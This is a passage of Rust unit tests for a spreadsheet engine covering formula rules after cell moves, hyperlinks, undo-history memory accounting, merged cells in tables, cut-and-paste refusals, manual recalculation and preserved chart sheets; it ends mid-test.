fn a_rule_follows_its_top_left_through_a_partial_cell_delete() {
    let mut s = s();
    s.execute("home.conditionalFormat", json!({"range": "A1:C3", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("data.validation", json!({"range": "A1:C3", "type": "custom", "formula1": "=A1<>B1"})).unwrap();
    s.execute("home.deleteCells", json!({"range": "A1", "shift": "up"})).unwrap();
    let sh = s.doc().unwrap().wb.sheets[0].clone();
    let rule = match &sh.cond_formats[0].rule {
        gridcraft_model::CfRule::Expression { formula, .. } => formula.trim_start_matches('=').to_string(),
        other => panic!("{other:?}"),
    };
    assert_eq!(rule, "A1>0");
    // The cell now at A1 came from A2, which compared itself with B2 (column B didn't move).
    assert_eq!(sh.validations[0].f1.trim_start_matches('='), "A1<>B2");
}

/// A column moved out of a rule's range takes its part of the rule reading what the column read:
/// a rule on B1:D1 testing the cell to its left, with D moved before B, still tests old C (now D)
/// at the moved cell, and a rule on the moved column alone still tests that column.
#[test]
fn a_moved_column_keeps_what_its_part_of_a_rule_reads() {
    let mut s = s();
    s.execute("home.conditionalFormat", json!({"range": "B1:D1", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("data.validation", json!({"range": "D2", "type": "custom", "formula1": "=D2>0"})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "D:D", "before": 1})).unwrap();
    let sh = s.doc().unwrap().wb.sheets[0].clone();
    let mut rules: Vec<String> = sh
        .cond_formats
        .iter()
        .map(|c| match &c.rule {
            gridcraft_model::CfRule::Expression { formula, .. } => {
                format!("{}@{}", formula.trim_start_matches('='), c.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(","))
            }
            other => format!("{other:?}"),
        })
        .collect();
    rules.sort();
    assert_eq!(rules, vec!["A1>0@C1:D1".to_string(), "D1>0@B1".to_string()]);
    assert_eq!(sh.validations[0].f1.trim_start_matches('='), "B2>0");
}

/// Internal hyperlinks keep the place they name as typed, as Excel's "Place in This Document"
/// links do: renaming or deleting a sheet, or inserting rows, leaves them as they were.
#[test]
fn internal_link_targets_stay_as_typed() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Lists"})).unwrap();
    let one = s.doc().unwrap().wb.sheet_index("Sheet1").unwrap();
    s.execute("insert.link", json!({"cell": "Sheet1!A1", "target": "Lists!B5"})).unwrap();
    s.execute("insert.link", json!({"cell": "Sheet1!A2", "target": "Sheet1!C9"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Sheet1"})).unwrap();
    let lists = s.doc().unwrap().wb.sheet_index("Lists").unwrap();
    s.execute("sheet.rename", json!({"sheet": lists, "name": "Data"})).unwrap();
    s.execute("home.deleteSheet", json!({"sheet": lists})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let one = wb.sheet_index("Sheet1").unwrap_or(one);
    let mut targets: Vec<String> = wb.sheets[one].hyperlinks.values().map(|h| h.target.clone()).collect();
    targets.sort();
    assert_eq!(targets, vec!["Lists!B5".to_string(), "Sheet1!C9".to_string()]);
}

#[test]
fn circle_invalid_says_when_its_scan_allowance_ended_early() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[-1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "A200000", "values": [[-1]]})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A5", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    let out = s.execute("data.circleInvalid", json!({})).unwrap();
    assert_eq!((out["invalid"].as_array().map(Vec::len), out["truncated"].as_bool()), (Some(1), Some(false)), "{out}");
    s.execute("data.validation", json!({"range": "A1:A200000", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    let out = s.execute("data.circleInvalid", json!({})).unwrap();
    assert_eq!(out["truncated"].as_bool(), Some(true), "{out}");
}

#[test]
fn history_charges_a_changed_sheets_comment_text() {
    let mut s = s();
    s.execute("review.newNote", json!({"cell": "A1", "text": "n".repeat(30_000), "author": "Example"})).unwrap();
    let older = (*s.doc().unwrap().wb).clone();
    s.execute("cell.set", json!({"cell": "B2", "input": "x"})).unwrap();
    let newer = (*s.doc().unwrap().wb).clone();
    // The older snapshot owns the comment text now that the sheet changed under it.
    assert!(crate::history_retained_bytes(&older, &newer) >= 30_000);
}

#[test]
fn history_charges_formatted_note_text_once_after_its_last_live_copy_is_cleared() {
    use std::sync::Arc;

    use gridcraft_model::preserved::PreservedNoteText;

    let mut s = s();
    let cells = ["A1", "B1", "C1"].map(|cell| CellRef::parse(cell).unwrap());
    for cell in ["A1", "B1", "C1"] {
        s.execute("review.newNote", json!({"cell": cell, "author": "A", "text": "Original"})).unwrap();
    }
    let mut xml = String::with_capacity(30_000);
    xml.push_str("<text><r><rPr><b/></rPr><t>Original</t></r></text>");
    let kept = Arc::new(PreservedNoteText { author: "A".into(), text: "Original".into(), xml });
    let sheet = Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    let [a, b, c] = cells;
    for (cell, format) in [(a, kept.clone()), (b, kept.clone()), (c, Arc::new((*kept).clone()))] {
        sheet.comments.get_mut(&cell).unwrap().preserved_note_text = Some(format);
    }
    let mut without_shared_format = (*s.doc().unwrap().wb).clone();
    let baseline = without_shared_format.sheet_mut(0).unwrap();
    for cell in [a, b] {
        baseline.comments.get_mut(&cell).unwrap().preserved_note_text = None;
    }

    s.execute("review.newNote", json!({"cell": "A1", "text": "Edited"})).unwrap();
    let doc = s.doc().unwrap();
    let sheet = doc.wb.active().unwrap();
    assert!(sheet.comments[&a].preserved_note_text.is_none());
    assert!(Arc::ptr_eq(sheet.comments[&b].preserved_note_text.as_ref().unwrap(), &kept));
    let baseline_bytes = crate::history_retained_bytes(&without_shared_format, &doc.wb);
    assert_eq!(doc.undo.last().unwrap().retained_bytes, baseline_bytes, "B1 still shares the allocation");

    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.clearComments", json!({"range": "A1:B1"})).unwrap();
    let doc = s.doc().unwrap();
    let sheet = doc.wb.active().unwrap();
    assert!(!sheet.comments.contains_key(&a) && !sheet.comments.contains_key(&b));
    assert_eq!(sheet.comments[&c].preserved_note_text.as_deref(), Some(kept.as_ref()));
    let baseline_bytes = crate::history_retained_bytes(&without_shared_format, &doc.wb);
    let format_bytes = std::mem::size_of_val(&*kept) + kept.author.capacity() + kept.text.capacity() + kept.xml.capacity();
    assert_eq!(doc.undo.last().unwrap().retained_bytes, baseline_bytes + format_bytes, "C1 has equal text in a separate allocation");

    let older = &doc.undo.last().unwrap().wb;
    let mut moved = (*doc.wb).clone();
    let mut other = gridcraft_model::Sheet::new("Other");
    other.comments.insert(CellRef::new(1, 2), older.active().unwrap().comments[&a].clone());
    moved.sheets.push(Arc::new(other));
    assert_eq!(crate::history_retained_bytes(older, &moved), baseline_bytes, "a move to another sheet keeps the allocation live");

    s.execute("edit.undo", json!({})).unwrap();
    let doc = s.doc().unwrap();
    for cell in [a, b] {
        let format = doc.wb.active().unwrap().comments[&cell].preserved_note_text.as_ref().unwrap();
        assert!(Arc::ptr_eq(format, &kept));
    }
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&doc.wb).unwrap()).unwrap();
    for cell in [a, b] {
        let note = &reopened.active().unwrap().comments[&cell];
        assert_eq!(note.text, "Original");
        assert!(note.preserved_note_text.as_ref().unwrap().xml.contains("<b"));
    }
}

#[test]
fn history_charges_the_storage_of_empty_comment_replies() {
    let mut s = s();
    s.execute("review.newComment", json!({"cell": "A1", "text": "c", "author": "Ann"})).unwrap();
    for _ in 0..500 {
        s.execute("review.replyComment", json!({"cell": "A1", "text": "", "author": ""})).unwrap();
    }
    let sheet = s.doc().unwrap().wb.sheet(0).unwrap().clone();
    // 500 replies of no text are still 500 elements.
    assert!(crate::sheet_text_bytes(&sheet) >= 500 * std::mem::size_of::<(String, String)>());
}

#[test]
fn tables_never_hold_merged_cells() {
    // Excel removes a table that contains a merged cell when it opens the file. Merging in a
    // table is refused; making or resizing a table over merged cells unmerges them; pasting into
    // a table skips the merges.
    let base = || {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1:D4", "values": [["A", "B", "C", "D"], [1, 2, 3, 4], [5, 6, 7, 8], [9, 10, 11, 12]]}))
            .unwrap();
        s
    };
    let merges = |s: &Session| s.doc().unwrap().wb.active().unwrap().merges.clone();

    let mut s = base();
    s.execute("insert.table", json!({"range": "A1:C4"})).unwrap();
    for id in ["home.mergeCells", "home.mergeCenter", "home.mergeAcross"] {
        for range in ["A2:B2", "A1:B1", "C3:D3"] {
            let e = s.execute(id, json!({"range": range})).unwrap_err().to_string();
            assert!(e.contains("can't merge cells in a table"), "{id} {range}: {e}");
        }
    }
    assert!(merges(&s).is_empty());
    s.execute("home.mergeCells", json!({"range": "E2:F2"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("E2:F2").unwrap()]);

    // A table over merged cells unmerges them; undo brings them back.
    let mut s = base();
    s.execute("home.mergeCells", json!({"range": "A2:B2"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "C3:D4"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "F1:G1"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C4"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("F1:G1").unwrap()]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(merges(&s).len(), 3);
    s.execute("edit.redo", json!({})).unwrap();

    // Resizing a table over merged cells is refused, as in Excel; the merge stays.
    let mut s = base();
    s.execute("insert.table", json!({"range": "A1:B4", "name": "T"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "C2:D2"})).unwrap();
    let e = s.execute("table.resize", json!({"table": "T", "range": "A1:C4"})).unwrap_err().to_string();
    assert!(e.contains("can't overlap merged cells"), "{e}");
    s.execute("home.unmergeCells", json!({"range": "C2:D2"})).unwrap();
    s.execute("table.resize", json!({"table": "T", "range": "A1:C4"})).unwrap();

    // Merged cells pasted into a table arrive unmerged; elsewhere they stay merged.
    s.execute("home.mergeCells", json!({"range": "E2:F3"})).unwrap();
    s.execute("edit.copy", json!({"range": "E2:F3"})).unwrap();
    s.execute("edit.paste", json!({"at": "A2"})).unwrap();
    s.execute("edit.paste", json!({"at": "H2"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("E2:F3").unwrap(), gridcraft_core::RangeRef::parse("H2:I3").unwrap()]);

    // The saved file has no merge inside the table.
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    let (back, _) = crate::io::open_bytes("t.xlsx", &bytes).unwrap();
    let sh = back.active().unwrap();
    assert_eq!(sh.tables.len(), 1);
    assert_eq!(sh.tables[0].range, gridcraft_core::RangeRef::parse("A1:C4").unwrap());
    assert!(sh.merges.iter().all(|m| sh.tables.iter().all(|t| !t.range.intersects(m))));
}

#[test]
fn hyperlink_function_makes_a_cell_link() {
    let mut s = s();
    s.link_policy = crate::links::LinkPolicy::Allow;
    s.execute("cell.set", json!({"cell": "A1", "input": "https://example.com/x"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=HYPERLINK(A1,\"Go\")"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "=HYPERLINK(\"google.com\")"})).unwrap();
    s.take_ui_requests();
    s.execute("link.open", json!({"cell": "B2"})).unwrap();
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("https://example.com/x".into())]);
    s.execute("link.open", json!({"cell": "C3"})).unwrap();
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("https://google.com".into())]);
    assert!(s.execute("link.open", json!({"cell": "A1"})).is_err());
    // a scheme-less address with a query, fragment or port opens over https too
    for (cell, input, url) in [
        ("D1", "=HYPERLINK(\"google.com?q=rust\")", "https://google.com?q=rust"),
        ("D2", "=HYPERLINK(\"google.com#results\")", "https://google.com#results"),
        ("D3", "=HYPERLINK(\"example.com:8443/x\")", "https://example.com:8443/x"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        s.execute("link.open", json!({"cell": cell})).unwrap();
        assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl(url.into())], "{input}");
    }
    // a table named like an address stays an internal target
    s.execute("range.setValues", json!({"range": "F1:G2", "values": [["a", "b"], [1, 2]]})).unwrap();
    s.execute("insert.table", json!({"range": "F1:G2", "name": "sales.data"})).unwrap();
    s.execute("cell.set", json!({"cell": "D4", "input": "=HYPERLINK(\"sales.data\")"})).unwrap();
    let link = crate::links::cell_link(&s.doc().unwrap().wb, 0, gridcraft_core::CellRef::parse("D4").unwrap()).unwrap();
    assert_eq!(link.target, "sales.data");
}

/// #1348: the selection a workbook opens with, and the one a sheet gets on its first visit, take
/// a merged active cell whole, as a click on it does: a merge at A1 and one elsewhere. A
/// selection the sheet remembers comes back as it was, even inside a merged cell.
#[test]
fn opening_and_switching_sheets_select_a_merged_active_cell_whole() {
    let mut wb = gridcraft_model::Workbook::new();
    let sh = wb.sheet_mut(0).unwrap();
    sh.set_value(CellRef::new(0, 0), Value::text("Timesheet"));
    sh.merges.push(gridcraft_core::RangeRef::parse("A1:AG1").unwrap());
    sh.merges.push(gridcraft_core::RangeRef::parse("C5:E6").unwrap());
    sh.view_active = CellRef::parse("C5").unwrap();
    let mut second = gridcraft_model::Sheet::new("Sheet2");
    second.merges.push(gridcraft_core::RangeRef::parse("A1:C2").unwrap());
    wb.sheets.push(std::sync::Arc::new(second));
    wb.sheets.push(std::sync::Arc::new(gridcraft_model::Sheet::new("Sheet3")));
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let sel = |s: &Session| {
        let sel = &s.doc().unwrap().selection;
        (sel.a1(), sel.active.a1())
    };
    let pair = |a: &str, b: &str| (a.to_string(), b.to_string());

    let mut s = Session::new();
    s.execute("file.open", json!({"name": "timesheet.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(sel(&s), pair("C5:E6", "C5"), "on open, a merge away from A1");

    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(sel(&s), pair("A1:C2", "A1"), "first visit of a sheet, a merge at A1");
    s.execute("sheet.activate", json!({"sheet": "Sheet3"})).unwrap();
    assert_eq!(sel(&s), pair("A1", "A1"), "an unmerged A1 stays a single cell");

    // A remembered selection is not expanded again: set one inside Sheet2's merge directly.
    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    s.doc_mut().unwrap().selection = crate::Selection::at(CellRef::parse("B2").unwrap());
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    assert_eq!(sel(&s), pair("C5:E6", "C5"), "Sheet1's remembered selection");
    s.execute("selection.set", json!({"cell": "B3"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(sel(&s), pair("B2", "B2"), "a remembered selection comes back as it was");
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    assert_eq!(sel(&s), pair("B3", "B3"), "a remembered selection comes back as it was");
}

/// Paste Link would write links to the cells a cut empties, losing them: a cut can't be pasted
/// as links, and nothing changes.
#[test]
fn a_cut_is_not_pasted_as_links() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "link": true, "at": "E1"})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "B1"), v(&s, "E1")), (Value::Number(1.0), Value::Number(2.0), Value::Empty));
}

/// A cut pasted into a row the filter hides would skip every cell it writes, so the cells would
/// leave the sheet with the cut: it is refused and nothing changes. A visible row takes it.
#[test]
fn a_cut_is_not_pasted_into_filtered_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=5 {
        rows.push(json!([format!("v{i}"), if i == 3 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [[1, 2]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.cut", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "A3:B3"})).unwrap();
    assert!(s.execute("edit.paste", json!({})).is_err());
    assert_eq!((v(&s, "E1"), v(&s, "F1")), (Value::Number(1.0), Value::Number(2.0)));
    assert_eq!(v(&s, "A3"), Value::from("v3"));
    s.execute("selection.set", json!({"range": "A4:B4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "A4"), v(&s, "B4"), v(&s, "E1")), (Value::Number(1.0), Value::Number(2.0), Value::Empty));
}

/// A taller cut, or one pasted at an explicit cell, goes straight down: refused when a row the
/// filter hides is among the rows it would land on, and nothing changes. A visible place takes it.
#[test]
fn an_anchored_cut_is_not_pasted_over_filtered_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=5 {
        rows.push(json!([format!("v{i}"), if i == 3 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "A10", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.cut", json!({"range": "A10:B11"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "A2"})).is_err());
    assert_eq!((v(&s, "A10"), v(&s, "B11")), (Value::Number(1.0), Value::Number(4.0)));
    assert_eq!((v(&s, "A2"), v(&s, "A3")), (Value::from("v2"), Value::from("v3")));
    s.execute("edit.paste", json!({"at": "A4"})).unwrap();
    assert_eq!((v(&s, "A4"), v(&s, "B5"), v(&s, "A10")), (Value::Number(1.0), Value::Number(4.0), Value::Empty));
}

/// Skip Blanks would empty a cut's blank cells along with their note and format, then skip them:
/// a cut takes no Paste Special option, and nothing changes.
#[test]
fn a_cut_is_not_pasted_skipping_blanks() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1]]})).unwrap();
    s.execute("review.newNote", json!({"cell": "B1", "text": "note", "author": "Example"})).unwrap();
    s.execute("home.bold", json!({"range": "B1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": true, "at": "E1"})).is_err());
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let b1 = CellRef::parse("B1").unwrap();
    assert!(sh.comments.contains_key(&b1));
    assert!(d.wb.styles.get(sh.style_id(b1)).font.bold);
    assert_eq!((v(&s, "A1"), v(&s, "E1")), (Value::Number(1.0), Value::Empty));
}

/// Transposing a cut would move references to it as if it were not transposed: refused, and a
/// formula reading the cut cells still reads them.
#[test]
fn a_cut_is_not_pasted_transposed() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("cell.set", json!({"cell": "H1", "input": "=B1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E5"})).is_err());
    assert_eq!(formula_at(&s, "H1").as_deref(), Some("B1"));
    assert_eq!((v(&s, "A1"), v(&s, "B1"), v(&s, "E5"), v(&s, "E6")), (Value::Number(1.0), Value::Number(2.0), Value::Empty, Value::Empty));
}

/// A cut lands in one place: onto a larger or differently shaped selection it is refused, as in
/// Excel, rather than tiled.
#[test]
fn a_cut_is_not_pasted_over_a_larger_area() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[5]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1"})).unwrap();
    s.execute("selection.set", json!({"range": "E1:E3"})).unwrap();
    assert!(s.execute("edit.paste", json!({})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "E1"), v(&s, "E2"), v(&s, "E3")), (Value::Number(5.0), Value::Empty, Value::Empty, Value::Empty));
}

/// A paste operation or a partial paste (values only) of a cut would empty the cut cells and
/// combine or keep only part of them: refused, and nothing changes.
#[test]
fn a_cut_is_not_pasted_with_an_operation_or_in_part() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[5]]})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [[2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "operation": "add", "at": "E1"})).is_err());
    assert!(s.execute("edit.pasteSpecial", json!({"what": "values", "at": "E1"})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "E1")), (Value::Number(5.0), Value::Number(2.0)));
}

/// A refused paste leaves the cut pending: a plain Paste onto one cell, or onto an area of the cut's
/// size, still moves it.
#[test]
fn a_refused_cut_paste_leaves_the_cut_to_paste_plainly() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E5"})).is_err());
    s.execute("selection.set", json!({"range": "E1"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "E1"), v(&s, "F1")), (Value::Empty, Value::Number(1.0), Value::Number(2.0)));
    assert!(s.clipboard.is_none());
    s.execute("edit.cut", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "C3:D3"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "E1"), v(&s, "C3"), v(&s, "D3")), (Value::Empty, Value::Number(1.0), Value::Number(2.0)));
}

#[test]
fn opt_in_recalculates_manual_xlsx_if_when_the_unavailable_arm_is_skipped() {
    use gridcraft_calc::{Calc, SavedFormulaReason};
    use gridcraft_core::CellError;
    use gridcraft_model::{CalcMode, Cell, Formula, Workbook};

    let at = |name| CellRef::parse(name).unwrap();
    let mut source = Workbook::new();
    source.calc.mode = CalcMode::Manual;
    let sheet = source.sheet_mut(0).unwrap();
    sheet.set_value(at("A1"), Value::Number(4.0));
    for (name, formula, cached) in [
        ("B1", "=IF(FALSE,AddInFunction(),A1)", 4.0),
        ("C1", "=IF(TRUE,AddInFunction(),A1)", 12.0),
        ("D1", "=A1*2", 8.0),
        ("E1", "=IF(TRUE,A1,AddInFunction())", 4.0),
    ] {
        sheet.cells.set(at(name), Cell { value: Value::Number(cached), ..Cell::formula(Formula::new(formula)) });
    }
    // A manual edit leaves the old formula results in the saved XLSX.
    sheet.set_value(at("A1"), Value::Number(7.0));
    let bytes = gridcraft_xlsx::write_xlsx(&source).unwrap();
    let (mut loaded, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let value = |book: &Workbook, name| book.sheet(0).unwrap().value(at(name));
    assert_eq!(loaded.calc.mode, CalcMode::Manual);
    assert_eq!(value(&loaded, "A1"), Value::Number(7.0));
    assert_eq!(value(&loaded, "B1"), Value::Number(4.0));
    assert_eq!(value(&loaded, "C1"), Value::Number(12.0));

    let mut ordinary = loaded.clone();
    Calc::new().recalc_all(&mut ordinary);
    assert_eq!(value(&ordinary, "B1"), Value::Number(7.0));
    assert_eq!(value(&ordinary, "C1"), Value::Error(CellError::Name));
    assert_eq!(value(&ordinary, "D1"), Value::Number(14.0));
    assert_eq!(value(&ordinary, "E1"), Value::Number(7.0));

    let mut calc = Calc::new();
    let retained = calc.recalc_all_with_saved_unavailable(&mut loaded);
    assert_eq!(value(&loaded, "B1"), Value::Number(7.0), "the stale saved result must not hide the local arm");
    assert_eq!(value(&loaded, "C1"), Value::Number(12.0));
    assert_eq!(value(&loaded, "D1"), Value::Number(14.0));
    assert_eq!(value(&loaded, "E1"), Value::Number(7.0));
    assert_eq!(retained, [((0, at("C1")), SavedFormulaReason::UnknownFunction)]);

    loaded.sheet_mut(0).unwrap().set_value(at("A1"), Value::Number(9.0));
    calc.cells_changed(&mut loaded, &[(0, at("A1"))]);
    assert_eq!(value(&loaded, "B1"), Value::Number(7.0));
    calc.recalc_all(&mut loaded);
    assert_eq!(value(&loaded, "B1"), Value::Number(9.0));
    assert_eq!(value(&loaded, "C1"), Value::Number(12.0));
    assert_eq!(value(&loaded, "D1"), Value::Number(18.0));
    assert_eq!(value(&loaded, "E1"), Value::Number(9.0));

    loaded.calc.mode = CalcMode::Automatic;
    loaded.sheet_mut(0).unwrap().set_value(at("A1"), Value::Number(11.0));
    calc.cells_changed(&mut loaded, &[(0, at("A1"))]);
    assert_eq!(value(&loaded, "B1"), Value::Number(11.0), "the local arm remains in the graph");
    assert_eq!(value(&loaded, "C1"), Value::Number(12.0));
    assert_eq!(value(&loaded, "D1"), Value::Number(22.0));
    assert_eq!(value(&loaded, "E1"), Value::Number(11.0));
}

const ACTIVE_CHART_PLOT: &str = concat!(
    r#"<c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart"><c:chart><c:plotArea>"#,
    r#"<c:pieChart><c:ser><c:idx val="0"/><c:order val="0"/><c:val><c:numRef><c:f>Data!$A$1</c:f>"#,
    r#"</c:numRef></c:val></c:ser></c:pieChart></c:plotArea></c:chart></c:chartSpace>"#,
);

fn chart_active_session() -> Session {
    use gridcraft_model::{Preserved, PreservedPart, PreservedRel, PreservedSheet, Sheet, Workbook};

    let mut wb = Workbook::new();
    wb.sheet_mut(0).unwrap().name = "Data".into();
    wb.sheet_mut(0).unwrap().set_value(CellRef::new(0, 0), Value::number(42.0));
    wb.sheets.push(Sheet::new("More").into());

    let relationship = |kind: &str, target: &str| PreservedRel {
        id: "rId1".into(),
        rel_type: format!("http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}"),
        target: target.into(),
        ..Default::default()
    };
    let part = |name: &str, kind: &str, xml: &str, rels| PreservedPart {
        name: name.into(),
        content_type: format!("application/vnd.openxmlformats-officedocument.{kind}+xml"),
        data: xml.as_bytes().into(),
        rels,
        ..Default::default()
    };
    let chart_sheet = "xl/chartsheets/sheet1.xml";
    let drawing = "xl/drawings/drawing1.xml";
    let chart = "xl/charts/chart1.xml";
    wb.preserved = Some(
        Preserved {
            rels: vec![relationship("chartsheet", chart_sheet)],
            sheets: vec![PreservedSheet { name: "Chart1".into(), rel_id: "rId1".into(), before: 1, sheet_id: 3, ..Default::default() }],
            parts: vec![
                part(
                    chart_sheet,
                    "spreadsheetml.chartsheet",
                    concat!(
                        r#"<chartsheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" "#,
                        r#"xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">"#,
                        r#"<sheetViews><sheetView workbookViewId="0" tabSelected="1"/></sheetViews><drawing r:id="rId1"/></chartsheet>"#,
                    ),
                    vec![relationship("drawing", drawing)],
                ),
                part(
                    drawing,
                    "drawing",
                    r#"<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"/>"#,
                    vec![relationship("chart", chart)],
                ),
                part(chart, "drawingml.chart", ACTIVE_CHART_PLOT, vec![]),
            ],
            ..Default::default()
        }
        .into(),
    );
    wb.active_sheet.set_imported_chart(Some(0));
    let bytes = crate::io::save_bytes(&wb, "chart-active.xlsx").unwrap();
    let mut session = Session::new();
    session.execute("file.open", json!({"name": "chart-active.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(session.doc().unwrap().wb.active_sheet.imported_chart(), Some(0));
    session
}

fn saved_chart_view(s: &mut Session) -> (usize, Option<usize>) {
    let response = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(response["base64"].as_str().unwrap()).unwrap();
    let (wb, _) = crate::io::open_bytes("chart-active.xlsx", &bytes).unwrap();
    let kept = wb.preserved.as_deref().unwrap();
    assert_eq!(kept.sheets[0].name, "Chart1");
    let chart = kept.parts.iter().find(|part| part.content_type.ends_with("drawingml.chart+xml")).unwrap();
    assert_eq!(chart.data.as_ref(), ACTIVE_CHART_PLOT.as_bytes());
    (wb.active_sheet(), wb.active_sheet.imported_chart())
}

#[test]
fn qualified_go_to_and_selection_save_the_target_worksheet() {
    for (command, params) in [("edit.goTo", json!({"reference": "'Data'!C3"})), ("selection.set", json!({"range": "Data!C3"}))] {
        let mut s = chart_active_session();
        s.execute("selection.set", json!({"range": "B2"})).unwrap();
        s.execute("edit.goTo", json!({"reference": "B3"})).unwrap();
        assert!(s.execute("selection.set", json!({"range": "Data!C3", "active": "invalid"})).is_err());
        assert_eq!(s.doc().unwrap().selection.a1(), "B3");
        assert_eq!(saved_chart_view(&mut s), (0, Some(0)), "bare or refused selection");
        assert_eq!(s.execute(command, params).unwrap()["selection"], "C3");
        assert_eq!(saved_chart_view(&mut s), (0, None), "{command}");
        assert!(!s.doc().unwrap().is_dirty());
    }
}

#[test]
fn rejected_cross_worksheet_selection_preserves_the_chart_tab_and_selection() {
    let mut s = chart_active_session();
    s.execute("selection.set", json!({"range": "B3:D5", "active": "C4"})).unwrap();
    let initial = s.doc().unwrap().selection.clone();
    let remembered = s.doc().unwrap().sheet_selections.clone();

